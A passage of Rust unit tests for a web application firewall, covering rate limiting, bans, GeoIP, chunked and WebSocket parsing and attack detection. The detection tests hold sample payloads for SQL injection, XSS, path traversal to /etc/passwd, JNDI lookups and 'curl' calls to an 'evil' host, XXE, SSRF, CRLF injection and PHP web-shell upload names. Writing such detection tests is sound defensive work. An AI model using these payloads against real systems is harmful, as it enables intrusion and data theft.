        assert!(!check_rate_limit(&mut rates, "s1", "1.2.3.4", 2, 125));
        assert!(check_rate_limit(&mut rates, "s1", "1.2.3.4", 2, 130));
        // Sliding window: 120s and 125s are still inside 60s window at 179s, cleared at 186s
        assert!(check_rate_limit(&mut rates, "s1", "1.2.3.4", 2, 179));
        assert!(!check_rate_limit(&mut rates, "s1", "1.2.3.4", 2, 240));

        // Auto-ban TTL triggers at threshold and expires cleanly
        let mut strikes = HashMap::new();
        let mut bans = HashMap::new();
        assert!(record_strike_and_maybe_autoban(&mut strikes, &mut bans, "203.0.113.5", "sqli", 3, 5, 1000).is_none());
        assert!(record_strike_and_maybe_autoban(&mut strikes, &mut bans, "203.0.113.5", "xss", 3, 5, 1010).is_none());
        let b = record_strike_and_maybe_autoban(&mut strikes, &mut bans, "203.0.113.5", "lfi", 3, 5, 1020).unwrap();
        assert_eq!(b.expires_at, 1320);
        assert!(bans.contains_key("203.0.113.5"));
        assert!(record_strike_and_maybe_autoban(&mut strikes, &mut bans, "198.51.100.1", "sqli", 3, 5, 1321).is_none());
        assert!(!bans.contains_key("203.0.113.5"));
    }

    #[test]
    fn geoip_binary_search_v4_and_v6() {
        let path = format!("/tmp/cero_waf_geo_test_{}.csv", std::process::id());
        fs::write(
            &path,
            "10.0.0.0/8,US,United States,37.7,-97.0\n203.0.113.0/24,ID,Indonesia,-6.2,106.8\n2001:db8::/32,DE,Germany,50.1,8.7\n",
        )
        .unwrap();
        let idx = load_geoip_csv(&path);
        let _ = fs::remove_file(&path);
        assert_eq!(idx.len(), 3);
        assert_eq!(lookup_geo(&idx, "203.0.113.42").unwrap().country_code, "ID");
        assert_eq!(lookup_geo(&idx, "2001:db8::1").unwrap().country_code, "DE");
        assert!(lookup_geo(&idx, "198.51.100.5").is_none());
    }

    #[tokio::test]
    async fn chunked_body_decoder_valid_malformed_and_limit() {
        let (mut w, mut r) = tokio::io::duplex(1024);
        w.write_all(b"5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n").await.unwrap();
        drop(w);
        assert_eq!(read_chunked_body(&mut r, b"", 64).await.unwrap(), b"hello world");

        let (mut w2, mut r2) = tokio::io::duplex(1024);
        w2.write_all(b"Z\r\nbad\r\n").await.unwrap();
        drop(w2);
        assert_eq!(read_chunked_body(&mut r2, b"", 64).await.unwrap_err(), 400);

        let (mut w3, mut r3) = tokio::io::duplex(1024);
        w3.write_all(b"10\r\n0123456789abcdef\r\n0\r\n\r\n").await.unwrap();
        drop(w3);
        assert_eq!(read_chunked_body(&mut r3, b"", 8).await.unwrap_err(), 413);
    }

    #[test]
    fn aggregates_overview_and_geo_points() {
        let cfg = WafConfig { sites: vec![test_site("block")], ..Default::default() };
        let stats = WafStats { total_requests: 10, blocked_requests: 2, logged_requests: 1, ..Default::default() };
        let events = vec![
            WafEvent { ts: 3600 * 100, client_ip: "203.0.113.5".into(), country: "US".into(), country_name: "United States".into(), lat: Some(37.7), lon: Some(-97.0), host: "cerosphere.my.id".into(), method: "GET".into(), uri: "/login?a=1".into(), risk_type: "sqli".into(), rule_id: "builtin-sqli".into(), rule_name: "SQLi".into(), action: "blocked".into(), site_id: "s1".into(), ua: "sqlmap".into() },
            WafEvent { ts: 3600 * 100, client_ip: "203.0.113.5".into(), country: "US".into(), country_name: "United States".into(), lat: Some(37.7), lon: Some(-97.0), host: "cerosphere.my.id".into(), method: "GET".into(), uri: "/login?a=2".into(), risk_type: "xss".into(), rule_id: "builtin-xss".into(), rule_name: "XSS".into(), action: "blocked".into(), site_id: "s1".into(), ua: "curl".into() },
        ];
        let ov = build_overview(&cfg, &stats, &events, WafRuntimeStatus { running: true, listen_addr: "0.0.0.0:8088".into(), last_error: String::new(), geoip_loaded: 1, mode: "standalone".into(), tls_enabled: false, updated_at: 3600 * 100 }, 3600 * 100);
        assert_eq!(ov.top_ips[0].key, "203.0.113.5");
        assert_eq!(ov.top_ips[0].count, 2);
        assert_eq!(ov.top_uris[0].key, "/login");
        assert_eq!(ov.geo_points.len(), 1);
        assert_eq!(ov.hourly_24h[23].count, 2);
    }

    #[test]
    fn deobfuscates_sqli_xss_and_triple_encoding() {
        assert!(normalize_inspect("UNION/*x*/SELECT\t1").contains("union select"));
        assert!(normalize_inspect("UNION/**/ALL/**/SELECT  1").contains("union all select"));
        assert!(normalize_inspect("%25252e%25252e%25252fetc/passwd").contains("../etc/passwd"));
        assert!(normalize_inspect("&lt;script&gt;alert(1)&lt;/script&gt;").contains("<script>alert(1)</script>"));
        assert!(normalize_inspect(r"\u003cscript\u003e1").contains("<script>1"));
        let cfg = WafConfig::default();
        let site = test_site("block");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/?q=UNION/*a*/SELECT+1", &[], "", false, None).risk_type, "sqli");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "POST", "/c", &[], r"\u003cscript\u003ealert(1)", false, None).risk_type, "xss");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/f?p=%25252e%25252e%25252fetc/passwd", &[], "", false, None).risk_type, "lfi");
    }

    #[test]
    fn json_and_multipart_extraction() {
        let jhdr = vec![("Content-Type".into(), "application/json; charset=utf-8".into())];
        let (flat, bad) = extract_inspectable_body(&jhdr, br#"{"q":"un\u0069on select 1","nested":{"k":"v"}}"#);
        assert!(bad.is_none());
        assert!(flat.contains("union select 1"));
        assert_eq!(evaluate_request(&WafConfig::default(), &test_site("block"), "203.0.113.1", "POST", "/api", &jhdr, &flat, false, None).risk_type, "sqli");

        let mhdr = vec![("Content-Type".into(), "multipart/form-data; boundary=BND".into())];
        let mp_bad = b"--BND\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php.jpg\"\r\n\r\n<?php echo 1; ?>\r\n--BND--\r\n";
        let (_, bad_f) = extract_inspectable_body(&mhdr, mp_bad);
        assert_eq!(bad_f.as_deref(), Some("shell.php.jpg"));

        let mp_ok = b"--BND\r\nContent-Disposition: form-data; name=\"img\"; filename=\"photo.png\"\r\nContent-Type: image/png\r\n\r\n\x89PNGunion select 1\r\n--BND\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nhello\r\n--BND--\r\n";
        let (fields, bad_ok) = extract_inspectable_body(&mhdr, mp_ok);
        assert!(bad_ok.is_none());
        assert!(fields.contains("hello"));
        assert!(!fields.contains("union select"));
    }

    #[test]
    fn crs_ssti_xxe_nosqli_jndi_proto() {
        let cfg = WafConfig::default();
        let site = test_site("block");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/?x=${jndi:ldap://evil/a}", &[], "", false, None).risk_type, "jndi");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/?x={{7*7}}", &[], "", false, None).risk_type, "ssti");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "POST", "/xml", &[], "<!ENTITY x SYSTEM \"file:///etc/passwd\">", false, None).risk_type, "xxe");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "POST", "/login", &[], "{\"$ne\":\"\"}", false, None).risk_type, "nosqli");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "POST", "/obj", &[], "{\"__proto__\":{\"admin\":true}}", false, None).risk_type, "proto");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/.env", &[], "", false, None).risk_type, "lfi");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/?q=having+1=1", &[], "", false, None).risk_type, "sqli");
    }

    #[test]
    fn crs_extended_deser_crlf_ssrf_and_benign() {
        let cfg = WafConfig::default();
        let site = test_site("block");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/?f=phar:///tmp/x.phar", &[], "", false, None).risk_type, "deser");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "POST", "/api", &[], "rO0ABXNyABFqYXZh", false, None).risk_type, "deser");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/redir?u=x%0d%0aSet-Cookie:a=1", &[], "", false, None).risk_type, "crlf");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/fetch?u=http://2852039166/latest", &[], "", false, None).risk_type, "ssrf");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/?q=<svg+onfocus=alert(1)>", &[], "", false, None).risk_type, "xss");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/?cmd=curl+http://evil/x", &[], "", false, None).risk_type, "rce");
        assert_eq!(evaluate_request(&cfg, &site, "203.0.113.1", "GET", "/products?page=2&sort=name", &[], "", false, None).action, "allow");
    }

    #[test]
    fn js_challenge_cookie_sign_and_verify() {
        let c = make_challenge_cookie("203.0.113.9", 5000);
        let hdrs = vec![("Cookie".into(), format!("foo=bar; _cero_waf_ok={c}"))];
        assert!(verify_challenge_cookie(&hdrs, "203.0.113.9", 5010));
        assert!(!verify_challenge_cookie(&hdrs, "203.0.113.10", 5010));
        assert!(!verify_challenge_cookie(&hdrs, "203.0.113.9", 6801));
        assert!(!verify_challenge_cookie(&[("Cookie".into(), "_cero_waf_ok=5000.deadbeef".into())], "203.0.113.9", 5010));
    }

    #[test]
    fn bruteforce_and_reset_epoch() {
        let mut strikes = HashMap::new();
        let mut bans = HashMap::new();
        assert!(record_strike_and_maybe_autoban(&mut strikes, &mut bans, "198.51.100.7", "bruteforce", 2, 10, 2000).is_none());
        let ban = record_strike_and_maybe_autoban(&mut strikes, &mut bans, "198.51.100.7", "bruteforce", 2, 10, 2005).unwrap();
        assert_eq!(ban.reason, "bruteforce");
        assert_eq!(ban.expires_at, 2605);
        let st = WafStats { total_requests: 5, reset_epoch: 123456789, ..Default::default() };
        let parsed: WafStats = serde_json::from_str(&serde_json::to_string(&st).unwrap()).unwrap();
        assert_eq!(parsed.reset_epoch, 123456789);
    }

    #[tokio::test]
    async fn chunked_streaming_prefix_and_tail() {
        let c1 = vec![b'a'; 10];
        let c2 = vec![b'b'; 20];
        let c3 = vec![b'c'; 15];
        let mut wire = Vec::new();
        for c in [&c1, &c2, &c3] {
            wire.extend_from_slice(format!("{:x}\r\n", c.len()).as_bytes());
            wire.extend_from_slice(c);
            wire.extend_from_slice(b"\r\n");
        }
        wire.extend_from_slice(b"0\r\n\r\n");

        let (mut cw, mut cr) = tokio::io::duplex(256);
        cw.write_all(&wire).await.unwrap();
        drop(cw);

        let (prefix, rem, done) = read_chunked_prefix(&mut cr, b"", 100, 16).await.unwrap();
        assert!(!done);
        assert_eq!(prefix, c1);

        let (mut uw, mut ur) = tokio::io::duplex(256);
        write_chunk(&mut uw, &prefix).await.unwrap();
        stream_chunked_tail(&mut cr, &mut uw, &rem, prefix.len(), 100).await.unwrap();
        drop(uw);

        let decoded = read_chunked_body(&mut ur, b"", 100).await.unwrap();
        let mut expected = Vec::new();
        expected.extend_from_slice(&c1);
        expected.extend_from_slice(&c2);
        expected.extend_from_slice(&c3);
        assert_eq!(decoded, expected);

        let (mut cw2, mut cr2) = tokio::io::duplex(256);
        cw2.write_all(&wire).await.unwrap();
        drop(cw2);
        let (p2, r2, d2) = read_chunked_prefix(&mut cr2, b"", 40, 16).await.unwrap();
        assert!(!d2);
        let (mut uw2, _ur2) = tokio::io::duplex(256);
        assert_eq!(stream_chunked_tail(&mut cr2, &mut uw2, &r2, p2.len(), 40).await.unwrap_err(), 413);
    }

    #[test]
    fn multipart_filename_variants_cf_country_and_cc_cap() {
        let mhdr = vec![("Content-Type".into(), "multipart/form-data; boundary=BND".into())];
        for (disp, expect) in [
            ("filename=shell.php", "shell.php"),
            ("filename='a.phtml'", "a.phtml"),
            ("filename*=UTF-8''evil%2Ephp", "evil.php"),
            ("filename*=UTF-8''..%2fbad.txt", "../bad.txt"),
            ("filename=\"ok.php%00.png\"", "ok.php%00.png"),
        ] {
            let body = format!("--BND\r\nContent-Disposition: form-data; name=\"f\"; {disp}\r\n\r\ndata\r\n--BND--\r\n");
            let (_, bad) = extract_inspectable_body(&mhdr, body.as_bytes());
            assert_eq!(bad.as_deref(), Some(expect), "disp={disp}");
        }
        let ok = b"--BND\r\nContent-Disposition: form-data; name=\"f\"; filename=photo.png\r\n\r\n\x89PNGunion select 1\r\n--BND--\r\n";
        let (fields, bad_ok) = extract_inspectable_body(&mhdr, ok);
        assert!(bad_ok.is_none());
        assert!(!fields.contains("union select"));

        let trusted = vec!["127.0.0.1/32".into()];
        let h_id = vec![("CF-IPCountry".into(), "id".into())];
        assert_eq!(resolve_cf_country("127.0.0.1".parse().unwrap(), &h_id, &trusted).as_deref(), Some("ID"));
        assert!(resolve_cf_country("198.51.100.9".parse().unwrap(), &h_id, &trusted).is_none());
        assert!(resolve_cf_country("127.0.0.1".parse().unwrap(), &[("CF-IPCountry".into(), "XX".into())], &trusted).is_none());
        assert!(resolve_cf_country("127.0.0.1".parse().unwrap(), &[("CF-IPCountry".into(), "IND".into())], &trusted).is_none());

        let mut rates = HashMap::new();
        for i in 1..=6u32 {
            let (over, cnt) = check_rate_limit_count(&mut rates, "s1", "1.2.3.4", 2, 100 + i as u64);
            assert_eq!(cnt, i);
            assert_eq!(over, i > 2);
            assert!(post_challenge_cc_allowed(cnt, 2));
        }
        let (over7, cnt7) = check_rate_limit_count(&mut rates, "s1", "1.2.3.4", 2, 107);
        assert!(over7 && cnt7 == 7);
        assert!(!post_challenge_cc_allowed(cnt7, 2));
    }

    #[test]
    fn parses_and_unmasks_ws_client_frames() {
        let mask = [0x37, 0xFA, 0x21, 0x3D];
        let payload = b"1 UNION SELECT 1";
        let mut frame = vec![0x81, 0x80 | payload.len() as u8];
        frame.extend_from_slice(&mask);
        for (i, b) in payload.iter().enumerate() {
            frame.push(b ^ mask[i % 4]);
        }
        let hdr = parse_ws_frame_header(&frame).expect("7-bit masked frame");
        assert_eq!(hdr.opcode, 0x1);
        assert!(hdr.masked);
        assert_eq!(hdr.payload_len, payload.len());
        let plain = unmask_ws_payload(&frame[hdr.header_len..hdr.header_len + hdr.payload_len], hdr.mask_key);
        assert_eq!(&plain, payload);
        let d = evaluate_request(&WafConfig::default(), &test_site("block"), "203.0.113.1", "WS", "/ws", &[], &String::from_utf8_lossy(&plain), false, None);
        assert_eq!(d.action, "block");
        assert_eq!(d.risk_type, "sqli");

        let big_payload_len = 300u16;
        let mut f16 = vec![0x81, 0x80 | 126];
        f16.extend_from_slice(&big_payload_len.to_be_bytes());
        f16.extend_from_slice(&mask);
        let h16 = parse_ws_frame_header(&f16).expect("16-bit masked frame");
        assert_eq!(h16.payload_len, 300);
        assert_eq!(h16.header_len, 8);
    }

    #[test]
    fn hardens_headers_method_allowlist_path_rl_anomaly_and_threat_feed() {
        let raw = b"HTTP/1.1 200 OK\r\nServer: Apache/2.4\r\nX-Powered-By: PHP/8.2\r\nContent-Security-Policy: default-src 'self'\r\n\r\nhello";
        let end = raw.windows(4).position(|w| w == b"\r\n\r\n").unwrap();
        let out = harden_response_headers(raw, end, true, true, true, "default-src 'none'");
        let out_s = String::from_utf8(out).unwrap();
        assert!(!out_s.contains("Apache/2.4") && !out_s.contains("PHP/8.2"));
        assert!(out_s.contains("X-Content-Type-Options: nosniff"));
        assert!(out_s.contains("X-Frame-Options: SAMEORIGIN"));
        assert!(out_s.contains("Strict-Transport-Security: max-age=31536000"));
        assert!(out_s.contains("Content-Security-Policy: default-src 'self'")); // never overwrite backend CSP
        assert!(out_s.ends_with("\r\n\r\nhello"));

        let mut s = test_site("block");
        s.allowed_methods = vec!["GET".into(), "POST".into()];
        let dm = evaluate_request(&WafConfig::default(), &s, "203.0.113.1", "DELETE", "/x", &[], "", false, None);
        assert_eq!(dm.action, "block");
        assert_eq!(dm.status_code, 405);

        s.path_rate_limits = vec![
            PathRateLimit { path_prefix: "/api".into(), rpm: 60 },
            PathRateLimit { path_prefix: "/api/login".into(), rpm: 10 },
        ];
        assert_eq!(match_path_rate_limit(&s, "/api/login/check").unwrap().rpm, 10);
        assert_eq!(match_path_rate_limit(&s, "/api/items").unwrap().rpm, 60);
        assert!(match_path_rate_limit(&s, "/static/a.css").is_none());

        let mut cfg = WafConfig::default();
        cfg.anomaly_threshold = 6;
        let d_low = evaluate_request(&cfg, &test_site("block"), "203.0.113.1", "GET", "/?x=1%20union%20select%201", &[], "", false, None);
        assert_eq!(d_low.action, "log"); // weight 5 < threshold 6
        let d_high = evaluate_request(&cfg, &test_site("block"), "203.0.113.1", "GET", "/?x=1%20union%20select%201&y=<script>", &[], "", false, None);
        assert_eq!(d_high.action, "block"); // weight 5+3=8 >= 6

        let feed = "# comment\n203.0.113.0/24 ; bad\n198.51.100.7\nnot-an-ip\n999.1.1.1\n198.51.100.7\n";
        assert_eq!(parse_threat_feed_lines(feed, 10), vec!["203.0.113.0/24", "198.51.100.7"]);
    }
}
